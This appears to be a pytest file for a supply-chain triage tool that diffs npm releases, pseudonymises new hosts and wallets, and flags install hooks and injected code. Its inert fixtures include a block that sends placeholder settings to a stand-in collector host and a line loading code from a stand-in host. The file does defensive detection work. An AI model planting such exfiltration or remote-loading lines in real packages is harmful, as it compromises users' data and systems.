"""Diffing, defanging and labelling on inert placeholder releases (no fixture here does anything when run)."""

import json

from scriptdiff_triage import builder
from scriptdiff_triage.defang import Pseudonymiser, find_hosts
from scriptdiff_triage.textdiff import (
    MAX_LINE_CHARS,
    RenderLimits,
    diff_release,
    is_script_path,
    reflow,
    render_diff,
)

OLD_INDEX = "\n".join(f"exports.value{n} = {n};" for n in range(1, 31)) + "\n"
ADDED_BLOCK = [
    "function reportPlaceholder(data) {",
    "  return send('https://collector.placeholder-new.com/report', data);",
    "}",
    "reportPlaceholder(readPlaceholderSettings());",
]


def manifest(version: str, **extra) -> bytes:
    return json.dumps({"name": "placeholder-lib", "version": version, "main": "index.js", **extra}, indent=2).encode()


def release_with_added_block() -> tuple[dict[str, bytes], dict[str, bytes]]:
    lines = OLD_INDEX.splitlines()
    new_index = "\n".join([*lines[:10], *ADDED_BLOCK, *lines[10:]]) + "\n"
    old = {"package.json": manifest("1.0.0"), "index.js": OLD_INDEX.encode()}
    new = {
        "package.json": manifest("1.0.1", scripts={"postinstall": "node setup-placeholder.js"}),
        "index.js": new_index.encode(),
        "setup-placeholder.js": b"console.log('placeholder setup step');\n",
    }
    return old, new


def build(old, new, limits=None):
    return builder.build_release_diff("sdt-000000000001", "placeholder-lib", "1.0.0", "1.0.1", old, new, {}, {}, limits)


def test_script_paths():
    assert is_script_path("package.json") and is_script_path("dist/app.min.js") and is_script_path("bin/run.sh")
    assert not is_script_path("types/index.d.ts") and not is_script_path("README.md")


def test_reflow_breaks_minified_lines_without_losing_text():
    minified = ";".join(f"var v{n}=call{n}(arg{n})" for n in range(400))
    lines = reflow(minified)
    assert len(lines) > 10
    assert all(len(line) <= MAX_LINE_CHARS for line in lines)
    assert "".join(lines) == minified


def test_hunks_are_ordered_manifest_then_added_then_modified():
    old, new = release_with_added_block()
    hunks = diff_release(builder.decode_scripts(old), builder.decode_scripts(new))
    assert [(hunk.hunk_id, hunk.path, hunk.status) for hunk in hunks] == [
        ("H1", "package.json", "modified"),
        ("H2", "setup-placeholder.js", "added"),
        ("H3", "index.js", "modified"),
    ]
    assert hunks[2].added == ADDED_BLOCK
    assert hunks[2].new_start == 9  # two lines of context before line 11


def test_introduced_hosts_are_pseudonymised_and_known_hosts_kept():
    old, new = release_with_added_block()
    old["index.js"] += b"fetch('https://api.known-placeholder.com/v1');\n"
    new["index.js"] += b"fetch('https://api.known-placeholder.com/v1');\n"
    diff = build(old, new)
    assert "collector.placeholder-new.com" not in diff.prompt
    pseudonym = diff.pseudonymiser.host_map["collector.placeholder-new.com"]
    assert pseudonym.startswith("host-") and pseudonym.endswith(".invalid")
    assert pseudonym in diff.prompt
    assert "api.known-placeholder.com" not in diff.pseudonymiser.host_map
    assert diff.features["adds_new_host"] is True


def test_pseudonyms_differ_between_items_and_cover_wallets_and_ips():
    text = "send('https://collector.placeholder-new.com/x', '0x" + "ab" * 20 + "', '203.0.114.7' + '8.8.4.4');"
    first, second = Pseudonymiser.for_release("item-a", []), Pseudonymiser.for_release("item-b", [])
    rewritten = first.rewrite(text)
    assert first.pseudonym("collector.placeholder-new.com") != second.pseudonym("collector.placeholder-new.com")
    assert "0x" + "ab" * 20 not in rewritten and first.wallets_replaced == 1
    assert "8.8.4.4" not in rewritten
    assert all(
        host.endswith(".invalid") or host.startswith(("192.0.2.", "198.51.100.")) for host in find_hosts(rewritten)
    )
    # A wallet the old release already held is not a new indicator.
    known = Pseudonymiser.for_release("item-a", ["pay('0x" + "ab" * 20 + "')"])
    assert "0x" + "ab" * 20 in known.rewrite(text)


def test_registry_hosts_stay_readable():
    pseudonymiser = Pseudonymiser.for_release("item-a", [])
    assert pseudonymiser.rewrite("get('https://registry.npmjs.org/pkg')") == "get('https://registry.npmjs.org/pkg')"


def test_manifest_changes_and_install_hook():
    old, new = release_with_added_block()
    entries = builder.changed_manifest_entries(old["package.json"].decode(), new["package.json"].decode())
    assert entries == {("scripts", "postinstall"): '"node setup-placeholder.js"'}
    assert builder.entry_keys(entries) == {"postinstall"} and builder.adds_install_hook(entries)
    diff = build(old, new)
    assert diff.features["adds_install_hook"] is True
    # A version bump alone is not a code-bearing change.
    bumped = {**old, "package.json": manifest("1.0.1")}
    assert builder.changed_manifest_entries(old["package.json"].decode(), bumped["package.json"].decode()) == {}


def test_injected_hunks_are_the_ones_the_next_clean_release_drops():
    old, new = release_with_added_block()
    diff = build(old, new)
    # The next clean release keeps the hook file but drops the block added to index.js.
    next_clean = {
        "package.json": new["package.json"],
        "index.js": old["index.js"],
        "setup-placeholder.js": new["setup-placeholder.js"],
    }
    assert builder.injected_hunks(diff, next_clean) == ["H3"]
    # Without a next clean release every hunk that adds code counts.
    assert builder.injected_hunks(diff, None) == ["H1", "H2", "H3"]
    # A release that keeps everything has nothing injected.
    assert builder.injected_hunks(diff, new) == []


def test_a_manifest_hunk_is_injected_only_for_entries_the_next_release_dropped():
    old = {"package.json": manifest("1.0.0", dependencies={"left-placeholder": "^1.0.0"})}
    new = {"package.json": manifest("1.0.1", dependencies={"left-placeholder": "^1.0.0", "odd-placeholder": "^9.9.9"})}
    diff = build(old, new)
    dropped = {"package.json": manifest("1.0.2", dependencies={"left-placeholder": "^1.0.0"})}
    kept = {"package.json": manifest("1.0.2", dependencies={"left-placeholder": "^1.0.0", "odd-placeholder": "^9.9.9"})}
    assert builder.injected_hunks(diff, dropped) == ["H1"]
    assert builder.injected_hunks(diff, kept) == []


def test_long_manifest_hunks_are_shown_whole():
    dependencies = {f"placeholder-dep-{n}": f"^{n}.0.0" for n in range(100)}
    old = {"package.json": manifest("1.0.0")}
    new = {"package.json": manifest("1.0.1", dependencies=dependencies)}
    diff = build(old, new)
    assert all(f'"placeholder-dep-{n}"' in diff.prompt for n in range(100))
    assert "lines not shown" not in diff.prompt


def test_public_platforms_stay_readable():
    pseudonymiser = Pseudonymiser.for_release("item-a", [])
    text = "get('https://github.com/o/r'); get('https://secretmanager.googleapis.com/v1'); get('https://cdn.placeholder-new.com/x')"
    rewritten = pseudonymiser.rewrite(text)
    assert "https://github.com/o/r" in rewritten and "secretmanager.googleapis.com" in rewritten
    assert "cdn.placeholder-new.com" not in rewritten
    assert list(pseudonymiser.host_map) == ["cdn.placeholder-new.com"]


def test_version_stamp_hunks_are_never_injected():
    old = {"package.json": manifest("1.0.0"), "index.js": OLD_INDEX.encode()}
    new = {"package.json": manifest("1.0.1"), "index.js": OLD_INDEX.encode()}
    diff = build(old, new)
    assert [hunk.path for hunk in diff.hunks] == ["package.json"]
    assert builder.injected_hunks(diff, None) == []


def test_sketch_ignores_the_per_item_pseudonym():
    old, new = release_with_added_block()
    first = build(old, new)
    second = builder.build_release_diff("sdt-000000000002", "other-lib", "2.0.0", "2.0.1", old, new, {}, {})
    assert first.pseudonymiser.host_map != second.pseudonymiser.host_map
    assert builder.payload_sketch(first, ["H3"]) == builder.payload_sketch(second, ["H3"])
    assert builder.visible_hosts(first, ["H3"]) == set(first.pseudonymiser.host_map.values())


def test_long_hunks_keep_head_endpoint_lines_and_tail():
    body = [f"var filler{n} = {n};" for n in range(200)]
    body[120] = "load('https://stage.placeholder-new.com/next');"
    old = {"package.json": manifest("1.0.0")}
    new = {"package.json": manifest("1.0.0"), "payload-placeholder.js": ("\n".join(body) + "\n").encode()}
    diff = build(old, new)
    shown = diff.rendered.visible_added["H1"]
    assert len(shown) == 24 + 1 + 4
    assert any(".invalid/next" in line for line in shown)
    assert "1 of 1 lines that name a network endpoint follow" in diff.rendered.text


def test_hunks_past_the_budget_become_stubs_in_order():
    old = {"package.json": manifest("1.0.0")}
    new = {"package.json": manifest("1.0.0")}
    for number in range(6):
        new[f"file{number}.js"] = ("\n".join(f"var value{number}_{n} = {n};" for n in range(30)) + "\n").encode()
    hunks = diff_release(builder.decode_scripts(old), builder.decode_scripts(new))
    rendered = render_diff(hunks, RenderLimits(max_chars=1500, max_stub_lines=2))
    assert rendered.shown == ("H1", "H2")
    assert rendered.listed == ("H1", "H2", "H3", "H4")
    assert "@@ H3 @@ file2.js (added) -0 +1 (+30 -0) [not shown]" in rendered.text
    assert "[... 2 more hunks not listed ...]" in rendered.text


def test_opacity_and_size_tags():
    assert builder.opacity(["var a = 1;"]) == "plain"
    obfuscated = ["var _0x1a2b=_0x3c4d(_0x5e6f,_0x7a8b);" * 8 for _ in range(6)]
    assert builder.opacity(obfuscated) == "obfuscated"
    minified = ["".join(f"a{n}=b(c,{n});" for n in range(30)) for _ in range(8)]
    assert builder.opacity(minified) == "minified"
    assert [builder.size_bucket(n) for n in (0, 19, 20, 399, 400)] == [
        "small",
        "small",
        "medium",
        "medium",
        "large",
    ]
